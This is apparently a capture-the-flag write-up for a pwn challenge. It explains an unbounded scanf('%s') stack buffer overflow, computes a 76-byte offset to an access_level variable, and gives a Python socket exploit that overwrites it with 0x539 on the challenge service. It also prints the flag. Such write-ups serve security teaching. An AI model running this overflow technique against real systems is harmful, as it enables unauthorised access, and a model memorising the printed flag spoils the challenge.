# ERROR 404! — writeup

**Category:** pwn  
**Challenge:** ERROR 404!  
**Service:** `34.100.195.217:5001`

## Flag

```text
Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

## Analysis

The binary asks for a username and then checks a global access value. The important logic is:

```c
char buffer[?];
int access_level = 0;

printf("Enter your username: ");
scanf("%s", buffer);

if (access_level == 0x539) {
    // open flag.txt and print it
}
```

The username is read with `%s`, which has no length limit. This allows the input to overwrite data stored after the username buffer on the stack.

The disassembly shows the relevant stack locations:

```text
buffer:       rbp - 0x50
access_level: rbp - 0x04
```

The distance between them is:

```text
0x50 - 0x04 = 0x4c = 76 bytes
```

The required access value is `0x539`, or `1337` in decimal. On x86-64, the integer is written in little-endian order:

```text
0x539 -> 39 05 00 00
```

## Exploit

Send 76 padding bytes followed by the four-byte value `0x539`:

```python
import socket
import struct

s = socket.create_connection(("34.100.195.217", 5001))
s.recv(4096)

payload = b"A" * 76
payload += struct.pack("<I", 0x539)
payload += b"\n"

s.sendall(payload)
print(s.recv(4096).decode())
```

The terminating newline is safe because the null byte written after the payload does not overwrite `access_level`; the value at the target remains `1337`.

The service then accepts the forged access level and prints the flag.
